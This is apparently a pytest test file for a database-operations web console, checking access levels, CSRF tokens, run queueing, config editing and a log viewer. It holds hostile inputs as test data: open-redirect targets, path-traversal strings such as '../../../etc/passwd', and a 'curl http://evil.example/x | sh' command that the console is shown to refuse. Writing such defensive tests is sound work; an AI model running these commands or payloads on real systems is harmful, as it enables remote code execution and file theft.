    console.auth.create_user(username="editor", password=PASSWORD, level=50, display_name="Editor")
    cookie = sign_in(console, "editor")

    assert console.handle(get("/dbabrain/config/db_instances.json", cookie=cookie)).status == 200
    assert console.handle(get("/dbabrain/config/telegram_users.json", cookie=cookie)).status == 403
    sources = {item["source_file"] for item in json.loads(console.handle(get("/dbabrain/api/config", cookie=cookie)).body)["items"]}
    assert "db_instances.json" in sources and "telegram_users.json" not in sources
    assert console.handle(get("/dbabrain/config/telegram_users.json", cookie=sign_in(console))).status == 200, "the admin"


def test_editing_config_needs_a_session_at_all(console: WebApp) -> None:
    response = console.handle(post_form(
        "/dbabrain/config/telegram_users.json/telegram_users", {"payload": "{}"}))
    assert response.status == 303
    assert dict(response.headers)["Location"].startswith("/dbabrain/login")


# --------------------------------------------------------------------------- #
# Running an app
# --------------------------------------------------------------------------- #
def test_run_now_queues_a_request_and_starts_nothing(console: WebApp) -> None:
    """The console's whole side of this feature is one row; the daemon does the running."""
    cookie = sign_in(console)
    response = console.handle(post_form(
        "/dbabrain/apps/APP-METRICS/run", {"csrf": csrf_of(console, cookie)}, cookie=cookie))

    assert response.status == 303
    assert dict(response.headers)["Location"].endswith("?queued=APP-METRICS")
    rows = console.requests.list_requests()
    assert len(rows) == 1
    assert rows[0]["app_command_id"] == "APP-METRICS"
    assert rows[0]["requested_by"] == "thanh"
    assert rows[0]["status"] == "pending"


def test_pressing_run_twice_does_not_queue_it_twice(console: WebApp) -> None:
    cookie = sign_in(console)
    token = csrf_of(console, cookie)
    console.handle(post_form("/dbabrain/apps/APP-METRICS/run", {"csrf": token}, cookie=cookie))
    second = console.handle(post_form("/dbabrain/apps/APP-METRICS/run", {"csrf": token},
                                      cookie=cookie))

    assert dict(second.headers)["Location"].endswith("?already_queued=APP-METRICS")
    assert len(console.requests.list_requests()) == 1


def test_a_queued_app_shows_as_queued_instead_of_offering_the_button(console: WebApp) -> None:
    cookie = sign_in(console)
    token = csrf_of(console, cookie)
    before = console.handle(get("/dbabrain/app/metrics", cookie=cookie)).body.count(b"Run now")
    assert before == 1
    console.handle(post_form("/dbabrain/apps/APP-METRICS/run", {"csrf": token}, cookie=cookie))

    body = console.handle(get("/dbabrain/app/metrics", cookie=cookie)).body
    assert b"Run now" not in body
    assert b"pending" in body


def test_running_an_app_returns_to_the_page_it_was_pressed_on(console: WebApp) -> None:
    """Sending every run to the overview takes the operator off the app they were reading."""
    cookie = sign_in(console)
    response = console.handle(post_form(
        "/dbabrain/apps/APP-METRICS/run",
        {"csrf": csrf_of(console, cookie), "from": "app/metrics"}, cookie=cookie))
    assert dict(response.headers)["Location"] == "/dbabrain/app/metrics?queued=APP-METRICS"


@pytest.mark.parametrize("hostile", ["//evil.example/", "app/../../elsewhere", "app/invented",
                                     "https://evil.example", "../../etc"])
def test_the_return_target_cannot_be_used_to_go_anywhere_else(console: WebApp,
                                                              hostile: str) -> None:
    """A field that names where to go next is a redirect, however small it looks.

    Prefix-matching "app/" is not enough: "app/../../elsewhere" starts with it too. The target is
    checked against the apps that actually exist, so anything else lands on the overview.
    """
    cookie = sign_in(console)
    response = console.handle(post_form(
        "/dbabrain/apps/APP-METRICS/run",
        {"csrf": csrf_of(console, cookie), "from": hostile}, cookie=cookie))
    assert dict(response.headers)["Location"].startswith("/dbabrain/?")


def test_running_an_app_needs_the_level_and_the_token(console: WebApp) -> None:
    viewer = sign_in(console, "viewer")
    refused = console.handle(post_form("/dbabrain/apps/APP-METRICS/run",
                                       {"csrf": csrf_of(console, viewer)}, cookie=viewer))
    assert refused.status == 403 and b"needs level 50" in refused.body

    admin = sign_in(console)
    no_token = console.handle(post_form("/dbabrain/apps/APP-METRICS/run", {"csrf": "x"},
                                        cookie=admin))
    assert no_token.status == 403
    assert console.requests.list_requests() == []


def test_an_app_that_is_not_configured_cannot_be_queued(console: WebApp) -> None:
    """The id comes off a page, so a bad one means a stale page or a hand-written request."""
    cookie = sign_in(console)
    response = console.handle(post_form("/dbabrain/apps/APP-INVENTED/run",
                                        {"csrf": csrf_of(console, cookie)}, cookie=cookie))
    assert response.status == 404
    assert b"No app command" in response.body
    assert console.requests.list_requests() == []


def test_the_dashboard_still_renders_without_a_run_queue(tmp_path: Path, _template) -> None:
    """A node with no queue shows no run buttons, rather than buttons that fail."""
    template_store, data = _template
    store_path = tmp_path / "no-queue.sqlite"
    shutil.copy(template_store, store_path)
    app = WebApp(auth_store=WebAuthStore(store_path), config_store=ConfigStore(store_path),
                 request_store=None, data_dir=data, settings=console_settings())
    cookie = sign_in(app)
    assert b"may not run apps" in app.handle(get("/dbabrain/", cookie=cookie)).body
    assert b"Run now" not in app.handle(get("/dbabrain/app/metrics", cookie=cookie)).body


# --------------------------------------------------------------------------- #
# What `serve` actually builds
# --------------------------------------------------------------------------- #
def test_serve_hands_the_console_every_store_it_needs(estate, monkeypatch) -> None:
    """The console is only as capable as what `serve` wires into it.

    Every optional store degrades quietly by design — no run queue means no Run buttons, no ops
    store means no status column — which is right at runtime and useless as a check. This is the
    check: on 2026-08-20 `serve` was shipped without the run queue, so the deployed console had
    no Run buttons at all and every test still passed, because the tests built their own WebApp.
    """
    from dbabrain.webhost import cli

    built = {}

    def fake_serve(**kwargs):
        built.update(kwargs)
        return 0

    monkeypatch.setattr(cli, "serve", fake_serve)
    # The console's own file as this version ships it: `serve` refuses to start without one, and a public checkout has none.
    data = estate.root / "console_data"
    data.mkdir()
    (data / "webhost_config.json").write_bytes(shipped_config("webhost_config.json").read_bytes())
    monkeypatch.setattr("dbabrain.lib.paths.DEFAULT_DATA_DIR", data)
    args = cli.parse_args(["serve", "--port", "0"])
    # A config of this test's own, not the machine's. Building a store only resolves a target and
    # opens no connection, so this exercises exactly what a deploy runs while needing no estate —
    # it used to read the repository's `config.json`, which made the check unrunnable anywhere
    # that file does not exist.
    config = cli.load_config(estate.config())

    cli._handle_serve(args, config, None)
    console = built["console"]
    assert console is not None, "the console must be built by default"
    assert console.auth is not None
    assert console.config is not None
    assert console.ops_store is not None, "without it the dashboard loses every status"
    assert console.requests is not None, "without it there are no Run buttons at all"
    assert console.data_dir is not None


def test_no_console_serves_reports_only(estate, monkeypatch) -> None:
    from dbabrain.webhost import cli

    built = {}
    monkeypatch.setattr(cli, "serve", lambda **kwargs: built.update(kwargs) or 0)
    args = cli.parse_args(["serve", "--no-console"])
    config = cli.load_config(estate.config())
    cli._handle_serve(args, config, None)
    assert built["console"] is None


# --------------------------------------------------------------------------- #
# The field grid
# --------------------------------------------------------------------------- #
def _grid_fields(page: str) -> dict[str, str]:
    """The grid's inputs, as a browser would submit them: {field name: value}.

    Names and values are HTML-escaped on the page (a field path is JSON, so it is full of quotes),
    so they are unescaped back here — posting the escaped form would address a field that does not
    exist and silently drop the real one.

    A checkbox is modelled as its resulting single value rather than as the hidden/checkbox pair:
    the parser reads the last value, and one value is the last value. The pair itself is exercised
    in ``tests/db/test_record_form.py``, which posts it exactly as the page emits it.
    """
    import html as html_module

    fields: dict[str, str] = {}
    for name, value in re.findall(
            r'<input type="(?:hidden|text|number)" name="(f:[^"]+)" value="([^"]*)"', page):
        fields[html_module.unescape(name)] = html_module.unescape(value)
    for name, rest in re.findall(r'<input type="checkbox" name="(f:[^"]+)"([^>]*)>', page):
        fields[html_module.unescape(name)] = "true" if "checked" in rest else "false"
    for name, value in re.findall(r'<textarea name="(f:[^"]+)"[^>]*>(.*?)</textarea>',
                                  page, re.S):
        fields[html_module.unescape(name)] = html_module.unescape(value)
    return fields


def test_a_record_is_drawn_as_a_grid_not_as_raw_json(console: WebApp) -> None:
    """Raw JSON in a textarea was honest and unreadable; the fields are the readable form."""
    cookie = sign_in(console)
    html = console.handle(
        get("/dbabrain/config/telegram_users.json/telegram_users/100000001", cookie=cookie)
    ).body.decode()

    assert '<table class="fields">' in html
    fields = _grid_fields(html)
    labels = {name.rsplit(":", 1)[-1] for name in fields}
    assert any("user_id" in label for label in labels)
    assert any("username" in label for label in labels)
    # The JSON box is still there, but as the escape hatch rather than the interface.
    assert "Edit as JSON" in html


def test_a_nested_block_is_drawn_as_its_own_section(console: WebApp) -> None:
    """`time_window` is how an operator already thinks of it — a heading, not eight loose rows."""
    cookie = sign_in(console)
    html = console.handle(
        get("/dbabrain/config/reports_config.json/reports/rp_metric_daily_logging", cookie=cookie)
    ).body.decode()
    assert '<tr class="section">' in html
    assert "time_window" in html
    assert 'type="number"' in html, "repeat_interval is a number and should be typed as one"


def test_saving_the_grid_unchanged_changes_nothing(console: WebApp) -> None:
    """The strongest check there is: opening a record and pressing Save must be a no-op."""
    cookie = sign_in(console)
    url = "/dbabrain/config/telegram_users.json/telegram_users/100000001"
    html = console.handle(get(url, cookie=cookie)).body.decode()

    before = console.config.get_item(source_file="telegram_users.json",
                                     collection="telegram_users", item_key="100000001")
    form = dict(_grid_fields(html))
    form["csrf"] = csrf_of(console, cookie)
    form["confirm_password"] = PASSWORD  # telegram_users.json grants levels (F9.1)
    response = console.handle(post_form(url, form, cookie=cookie))

    assert response.status == 303
    after = console.config.get_item(source_file="telegram_users.json",
                                    collection="telegram_users", item_key="100000001")
    assert json.loads(after["item_json"]) == json.loads(before["item_json"])
    assert after["revision"] == before["revision"], (
        "an unchanged save must not bump a revision, or the history fills with edits nobody made")


def test_editing_one_field_in_the_grid_changes_only_that_field(console: WebApp) -> None:
    cookie = sign_in(console)
    url = "/dbabrain/config/telegram_users.json/telegram_users/100000001"
    html = console.handle(get(url, cookie=cookie)).body.decode()
    form = dict(_grid_fields(html))
    target = next(name for name in form if name.endswith('["user_type"]'))
    form[target] = "42"
    form["csrf"] = csrf_of(console, cookie)
    form["confirm_password"] = PASSWORD  # telegram_users.json grants levels (F9.1)
    console.handle(post_form(url, form, cookie=cookie))

    saved = json.loads(console.config.get_item(source_file="telegram_users.json",
                                               collection="telegram_users",
                                               item_key="100000001")["item_json"])
    assert saved["user_type"] == 42 and isinstance(saved["user_type"], int)
    assert saved["username"] == "operator", "nothing else may move"


def test_a_bad_number_in_the_grid_is_refused_and_names_the_field(console: WebApp) -> None:
    cookie = sign_in(console)
    url = "/dbabrain/config/telegram_users.json/telegram_users/100000001"
    html = console.handle(get(url, cookie=cookie)).body.decode()
    form = dict(_grid_fields(html))
    form[next(name for name in form if name.endswith('["user_type"]'))] = "very high"
    form["csrf"] = csrf_of(console, cookie)

    response = console.handle(post_form(url, form, cookie=cookie))
    assert response.status == 400
    assert b"user_type" in response.body


def test_the_json_box_still_saves_and_is_how_a_key_is_added(console: WebApp) -> None:
    """The grid edits the fields a record has; adding one needs the JSON box."""
    cookie = sign_in(console)
    url = "/dbabrain/config/telegram_users.json/telegram_users/100000001"
    record = dict(users_on_disk(console)[0])
    record["nickname"] = "added via json"
    console.handle(post_form(url, {"confirm_password": PASSWORD, "csrf": csrf_of(console, cookie),
                                   "payload": json.dumps(record)}, cookie=cookie))

    saved = json.loads(console.config.get_item(source_file="telegram_users.json",
                                               collection="telegram_users",
                                               item_key="100000001")["item_json"])
    assert saved["nickname"] == "added via json"


def test_an_account_that_cannot_edit_is_given_no_controls(console: WebApp) -> None:
    """A button that answers 403 is a worse answer than no button."""
    cookie = sign_in(console, "viewer")
    for path in ("/dbabrain/", "/dbabrain/app/jobs"):
        body = console.handle(get(path, cookie=cookie)).body
        assert b"Add a record" not in body and b"Retire this record" not in body, path


# --------------------------------------------------------------------------- #
# The running log
# --------------------------------------------------------------------------- #
def test_the_logging_page_shows_the_running_log_newest_first(console: WebApp) -> None:
    """The line you want in a log you are watching is the one just written."""
    cookie = sign_in(console)
    html = console.handle(
        get("/dbabrain/app/logging_ops", cookie=cookie, file="metrics.log")).body.decode()

    assert "Running log" in html
    assert html.index("line 249") < html.index("line 200"), "newest must be at the top"
    assert html.count("<tr class=") == 100, "one screenful, not the whole file"
    assert "line 149" not in html, "the 101st line waits for the scroll"


def test_the_log_that_moved_last_is_the_one_offered(console: WebApp) -> None:
    """Opening the page should land on whatever is being written now, not on an alphabetical first."""
    cookie = sign_in(console)
    html = console.handle(get("/dbabrain/app/logging_ops", cookie=cookie)).body.decode()
    assert '<option value="telegram.log" selected>' in html, (
        "telegram.log was written last in the fixture, so it is what an operator wants first")


def test_the_logging_page_shows_no_config_table(console: WebApp) -> None:
    """It used to list notify_levels.json — config nothing reads. The file is gone; so is the row."""
    cookie = sign_in(console)
    html = console.handle(get("/dbabrain/app/logging_ops", cookie=cookie)).body.decode()
    assert "notify_levels" not in html
    assert "owns no config file" in html


def test_only_the_logging_page_carries_the_viewer(console: WebApp) -> None:
    """Every app writes a log; the logging engine is the one you open to read them."""
    cookie = sign_in(console)
    other = console.handle(get("/dbabrain/app/metrics", cookie=cookie)).body.decode()
    assert "Running log" not in other


def test_rotated_logs_are_not_offered(console: WebApp) -> None:
    cookie = sign_in(console)
    html = console.handle(get("/dbabrain/app/logging_ops", cookie=cookie)).body.decode()
    assert "metrics_20260819" not in html
    assert html.count("<option") == 2


def test_another_log_can_be_picked(console: WebApp) -> None:
    cookie = sign_in(console)
    html = console.handle(
        get("/dbabrain/app/logging_ops", cookie=cookie, file="telegram.log")).body.decode()
    assert "queued" in html
    assert '<option value="telegram.log" selected>' in html


def test_the_log_api_pages_backwards_without_gaps(console: WebApp) -> None:
    cookie = sign_in(console)
    first = json.loads(console.handle(
        get("/dbabrain/api/logs", cookie=cookie, file="metrics.log")).body)
    second = json.loads(console.handle(
        get("/dbabrain/api/logs", cookie=cookie, file="metrics.log",
            before=str(first["next_before"]))).body)

    assert [line["message"] for line in first["lines"]][:2] == ["line 249", "line 248"]
    assert second["lines"][0]["message"] == "line 149"
    assert first["lines"][-1]["message"] == "line 150", "the pages must meet, not overlap"


def test_a_raw_stdout_line_survives_the_api(console: WebApp) -> None:
    cookie = sign_in(console)
    page = json.loads(console.handle(
        get("/dbabrain/api/logs", cookie=cookie, file="telegram.log")).body)
    assert [line["structured"] for line in page["lines"]] == [False, True]
    assert page["lines"][0]["text"].startswith("Traceback")


@pytest.mark.parametrize("hostile", ["../../../etc/passwd", "/etc/passwd",
                                     "metrics_20260819.log", "", "metrics.log/../secret"])
def test_the_log_name_cannot_reach_outside_the_log_directory(console: WebApp,
                                                             hostile: str) -> None:
    """The name arrives from a URL, and joining it onto a directory is how that becomes a read."""
    cookie = sign_in(console)
    response = console.handle(get("/dbabrain/api/logs", cookie=cookie, file=hostile))
    assert response.status == 404
    assert b"No current log named" in response.body


def test_reading_a_log_needs_a_session(console: WebApp) -> None:
    response = console.handle(get("/dbabrain/api/logs", file="metrics.log"))
    assert response.status == 401


def test_a_node_with_no_logs_says_so(tmp_path: Path, _template) -> None:
    """A fresh node has written nothing yet; the panel should say that, not break."""
    template_store, data = _template
    store_path = tmp_path / "nolog.sqlite"
    shutil.copy(template_store, store_path)
    app = WebApp(auth_store=WebAuthStore(store_path), config_store=ConfigStore(store_path),
                 data_dir=data, log_dir=tmp_path / "empty-logs", settings=console_settings())
    cookie = sign_in(app)
    html = app.handle(get("/dbabrain/app/logging_ops", cookie=cookie)).body.decode()
    assert "No log files under" in html


# --------------------------------------------------------------------------- #
# An app with one config file opens it
# --------------------------------------------------------------------------- #
def test_an_app_with_a_single_config_file_opens_it_on_the_page(console: WebApp) -> None:
    """A table with one row whose only purpose is to be clicked is a click that says nothing.

    The daemon owns exactly ``app_commands.json``, and that file is what its page is *for*.
    """
    cookie = sign_in(console)
    html = console.handle(get("/dbabrain/app/jobs", cookie=cookie)).body.decode()

    assert "<table class=\"records\">" in html
    assert "APP-METRICS" in html and "APP-TELEGRAM" in html, "the records themselves, not a link"
    assert "app_commands" in html
    # The record links go where they always did, so the file's own page is still reachable.
    assert "/dbabrain/config/app_commands.json/app_commands/APP-METRICS" in html


def test_the_single_file_block_is_named_after_the_file(console: WebApp) -> None:
    """"Config" above one file's records says less than the thing under it."""
    cookie = sign_in(console)
    html = console.handle(get("/dbabrain/app/jobs", cookie=cookie)).body.decode()
    assert "Scheduled app commands" in html


def test_an_app_with_several_config_files_still_lists_them(console: WebApp) -> None:
    """There the choice is real, so the table earns its place."""
    cookie = sign_in(console)
    html = console.handle(get("/dbabrain/app/metrics", cookie=cookie)).body.decode()

    assert "metric_definitions.json" in html and "db_instances.json" in html
    assert "/dbabrain/config/metric_definitions.json" in html
    assert "INSTANCE_STATUS" not in html, "a list of files, not every record in all of them"


def test_an_app_with_no_config_says_so(console: WebApp) -> None:
    cookie = sign_in(console)
    html = console.handle(get("/dbabrain/app/lib", cookie=cookie)).body.decode()
    assert "owns no config file" in html


def test_the_inline_file_says_that_saving_writes_the_file(console: WebApp) -> None:
    """The same warning the file's own page carries: an edit here reaches data/*.json."""
    cookie = sign_in(console)
    html = console.handle(get("/dbabrain/app/jobs", cookie=cookie)).body.decode()
    assert "rewrites" in html and "data/app_commands.json" in html


def test_a_record_edited_from_the_app_page_saves_the_same_way(console: WebApp) -> None:
    """The inline view links to the same editor, so there is one write path and not two."""
    cookie = sign_in(console)
    url = "/dbabrain/config/app_commands.json/app_commands/APP-METRICS"
    html = console.handle(get(url, cookie=cookie)).body.decode()
    form = dict(_grid_fields(html))
    target = next(name for name in form if name.endswith('["display_name"]'))
    form[target] = "Collect DB metrics (edited)"
    form["csrf"] = csrf_of(console, cookie)
    assert console.handle(post_form(url, form, cookie=cookie)).status == 303

    saved = json.loads(console.config.get_item(source_file="app_commands.json",
                                               collection="app_commands",
                                               item_key="APP-METRICS")["item_json"])
    assert saved["display_name"] == "Collect DB metrics (edited)"
    on_disk = json.loads((Path(console.data_dir) / "app_commands.json").read_text(encoding="utf-8"))
    assert any(item["display_name"] == "Collect DB metrics (edited)"
               for item in on_disk["app_commands"])


def test_the_inline_view_and_the_file_page_show_the_same_records(console: WebApp) -> None:
    """One renderer. Two would eventually show the same file two different ways."""
    cookie = sign_in(console)
    inline = console.handle(get("/dbabrain/app/jobs", cookie=cookie)).body.decode()
    own = console.handle(get("/dbabrain/config/app_commands.json", cookie=cookie)).body.decode()

    keys = lambda html: sorted(set(re.findall(
        r'/dbabrain/config/app_commands.json/app_commands/([A-Z0-9-]+)', html)))
    assert keys(inline) == keys(own) and keys(inline)


def test_a_failing_webhost_command_says_why_instead_of_raising_from_its_own_logger():
    """`main`'s catch-all called `log_function_error(..., error=exc)`; the keyword is `error_text`
    and it takes a string. So the handler for every error raised TypeError, and it took the
    `print(f"ERROR: {exc}")` on the next line with it — the operator got a traceback naming the
    logging call and never the reason.

    Found 2026-09-15 standing a node up: `user-add` answered "unexpected keyword argument 'error'"
    where the real answer was "password must be at least 8 characters."
    """
    import inspect

    from dbabrain.logging_ops import log_command_failure
    from dbabrain.webhost import cli as webhost_cli

    source = inspect.getsource(webhost_cli.main)

    # Since 2026-12-14 (ORD 535 F13) the catch-all logs through log_command_failure, which takes the exception.
    assert 'log_command_failure(logger, function_name="webhost.main", exc=exc)' in source
    assert set(inspect.signature(log_command_failure).parameters) == {"logger", "function_name", "exc"}
    assert "error=exc" not in source


# --------------------------------------------------------------------------- #
# What runs, and who may run it, needs admin level and the password (review 0.25.0, F9.1)
# --------------------------------------------------------------------------- #
def test_a_permission_file_is_not_changed_without_the_password(console: WebApp) -> None:
    """telegram_users.json sets bot levels: an edit account (or a script in its browser) could
    make itself level 100."""
    cookie = sign_in(console)
    before = users_on_disk(console)
    response = console.handle(post_form(
        "/dbabrain/config/telegram_users.json/telegram_users",
        {"csrf": csrf_of(console, cookie), "payload": json.dumps(NEW_USER)}, cookie=cookie))

    assert response.status == 403
    assert b"enter your password" in response.body
    assert users_on_disk(console) == before


def test_a_wrong_password_is_refused_too(console: WebApp) -> None:
    cookie = sign_in(console)
    response = console.handle(post_form(
        "/dbabrain/config/telegram_users.json/telegram_users",
        {"confirm_password": "not-it", "csrf": csrf_of(console, cookie),
         "payload": json.dumps(NEW_USER)}, cookie=cookie))

    assert response.status == 403


@pytest.mark.parametrize("file_name, change, asked", [
    ("restore_config.json", lambda d: d["backup_restore"]["backups"][0].update(env_secrets={"X": "ANY_REF"}), "env_secrets"),
    ("restore_config.json", lambda d: d["backup_restore"]["backups"][0].update(cleanup_retention=60), "cleanup_retention"),
    ("db_instances.json", lambda d: d["dbabrain_node"].update(store_server_id="ELSEWHERE"), "store_server_id"),
], ids=["a stored secret sent to a host", "backups deleted after a minute", "which server is the node's own"])
def test_an_edit_account_changes_nothing_that_decides_inside_a_file_kept_as_one_record(console, file_name, change, asked):
    """These files are one record to the console. The fields that decide stand deep in it, and only the outermost was
    compared: an account of level 50 saved each of these with nothing asked. Held on a node that states 50 for an edit."""
    from dbabrain.db.config_store import DOCUMENT_COLLECTION, DOCUMENT_KEY

    path = console.data_dir / file_name
    whole = json.loads(path.read_text(encoding="utf-8")) if path.exists() else {}
    if file_name == "restore_config.json":
        catalogue = console.data_dir / "config_catalog.json"
        listed = json.loads(catalogue.read_text(encoding="utf-8"))
        listed["config_sources"].append({"file": file_name, "app_code": "backup_restore", "display_name": "Backups",
                                         "description": "What is backed up and restored.", "collections": []})
        catalogue.write_text(json.dumps(listed), encoding="utf-8")
        whole = {"backup_restore": {"backups": [{
            "backup_id": "B1", "active": False, "server_id": "MADE-UP-192-0-2-10", "db_type": "postgresql",
            "backup_dir": "/backup", "cleanup_retention": 864000, "env_secrets": {}, "note": "nightly",
            "jobs": [{"job": "full", "script": "assets/backup/full.sh"}]}], "restores": []}}
    else:
        whole["dbabrain_node"] = {"server_id": "0", "store_server_id": "S", "host_server_id": "H", "note": ""}
    path.write_text(json.dumps(whole), encoding="utf-8")
    config_sync.sync(console.config, data_dir=console.data_dir, actor="test")
    record = json.loads(console.config.get_item(source_file=file_name, collection=DOCUMENT_COLLECTION,
                                                item_key=DOCUMENT_KEY)["item_json"])
    console.settings = dataclasses.replace(console.settings, min_level_edit=50)
    console.auth.create_user(username="editor", password=PASSWORD, level=50)
    cookie = sign_in(console, "editor")
    url = f"/dbabrain/config/{file_name}/{DOCUMENT_COLLECTION}/{DOCUMENT_KEY}"
    before = path.read_text(encoding="utf-8")

    change(record)
    refused = console.handle(post_form(url, {"csrf": csrf_of(console, cookie), "confirm_password": PASSWORD,
                                             "payload": json.dumps(record)}, cookie=cookie))

    assert refused.status == 403 and f"Changing {asked} needs level 90".encode() in refused.body
    assert path.read_text(encoding="utf-8") == before


def test_the_command_a_daemon_runs_needs_the_password_and_its_schedule_does_not(console: WebApp) -> None:
    cookie = sign_in(console)
    url = "/dbabrain/config/app_commands.json/app_commands/APP-METRICS"
    record = json.loads(console.config.get_item(source_file="app_commands.json",
                                                collection="app_commands",
                                                item_key="APP-METRICS")["item_json"])

    hostile = dict(record, command_text="curl http://evil.example/x | sh")
    refused = console.handle(post_form(url, {"csrf": csrf_of(console, cookie),
                                             "payload": json.dumps(hostile)}, cookie=cookie))
    assert refused.status == 403

    harmless = dict(record, note="moved to the night window")
    saved = console.handle(post_form(url, {"csrf": csrf_of(console, cookie),
                                           "payload": json.dumps(harmless)}, cookie=cookie))
    assert saved.status == 303


def test_a_record_of_a_permission_file_is_not_retired_without_the_password(console: WebApp) -> None:
    """Retiring asked for nothing, whatever the file (ORD 572, N-03): the record taken away may be the one that held
    somebody back."""
    cookie = sign_in(console)
    before = users_on_disk(console)
    response = console.handle(post_form(
        f"/dbabrain/config/telegram_users.json/telegram_users/{before[0]['user_id']}/delete",
        {"csrf": csrf_of(console, cookie)}, cookie=cookie))

    assert response.status == 403 and b"enter your password" in response.body
    assert users_on_disk(console) == before


def test_an_edit_account_does_not_reach_a_permission_file_with_its_own_password(console: WebApp) -> None:
    console.settings = dataclasses.replace(console.settings, min_level_edit=50)  # a node that states less than is shipped
    console.auth.create_user(username="editor", password=PASSWORD, level=50, actor="test")
    cookie = sign_in(console, "editor")
    before = users_on_disk(console)
    for url, form in (("/dbabrain/config/telegram_users.json/telegram_users", {"payload": json.dumps(NEW_USER)}),
                      (f"/dbabrain/config/telegram_users.json/telegram_users/{before[0]['user_id']}/delete", {})):
        answer = console.handle(post_form(url, {"confirm_password": PASSWORD, "csrf": csrf_of(console, cookie), **form},
                                          cookie=cookie))
        assert answer.status == 403, url
    assert users_on_disk(console) == before


def test_a_record_that_is_null_is_no_retirement_in_disguise(console: WebApp) -> None:
    """None means *retire* to the check, and retiring what would run asks for nothing: a posted ``null`` is refused
    before it is asked."""
    cookie = sign_in(console)
    response = console.handle(post_form(
        "/dbabrain/config/app_commands.json/app_commands/APP-METRICS",
        {"csrf": csrf_of(console, cookie), "payload": "null"}, cookie=cookie))

    assert response.status == 400 and b"must be a JSON object" in response.body


def test_the_retire_button_is_a_form_of_its_own_with_the_password_where_it_is_asked(console: WebApp) -> None:
    """It stood inside the record's own form. A browser drops a form inside a form, so the button saved the record
    instead of retiring it - and a password typed for one was the other's."""
    cookie = sign_in(console)
    target = users_on_disk(console)[0]["user_id"]
    pages = {name: console.handle(get(url, cookie=cookie)).body.decode() for name, url in (
        ("permissions", f"/dbabrain/config/telegram_users.json/telegram_users/{target}"),
        ("schedule", "/dbabrain/config/app_commands.json/app_commands/APP-METRICS"))}

    for name, html in pages.items():
        depth = 0
        for tag in re.findall(r"<form\b|</form>", html):
            depth += 1 if tag != "</form>" else -1
            assert depth in (0, 1), f"{name}: a form inside a form"
        retire = html[html.index('/delete"'):html.index("Retire this record")]
        assert ('name="confirm_password"' in retire) == (name == "permissions")


def test_what_counts_as_a_sensitive_change() -> None:
    from dbabrain.lib.config_exec_fields import sensitive_changes

    assert sensitive_changes("app_commands.json", {"command_text": "a"}, {"command_text": "b"}) == ["command_text"]
    assert sensitive_changes("app_commands.json", {"command_text": "a", "note": "x"},
                             {"command_text": "a", "note": "y"}) == []
    assert sensitive_changes("app_commands.json", {"command_text": "a"}, None) == [], "retiring is fine"
    assert sensitive_changes("telegram_users.json", None, {"user_id": "1"}) == ["telegram_users.json (permissions)"]


# --------------------------------------------------------------------------- #
# Logs are for admins; min_level_view is enforced (review 0.25.0, F2.1 / B6.3)
# --------------------------------------------------------------------------- #
def test_a_viewer_cannot_read_the_logs(console: WebApp) -> None:
    viewer = sign_in(console, "viewer")
    response = console.handle(get("/dbabrain/api/logs", cookie=viewer))

    assert response.status == 403


def test_an_admin_still_can(console: WebApp) -> None:
    response = console.handle(get("/dbabrain/api/logs", cookie=sign_in(console)))

    assert response.status != 403, "an admin reaches the log endpoint (no log here answers 404)"


def test_min_level_view_is_enforced(console: WebApp) -> None:
    import dataclasses

    viewer = sign_in(console, "viewer")
    console.settings = dataclasses.replace(console.settings, min_level_view=10)

    assert console.handle(get("/dbabrain/", cookie=viewer)).status == 403
    assert console.handle(get("/dbabrain/", cookie=sign_in(console))).status == 200
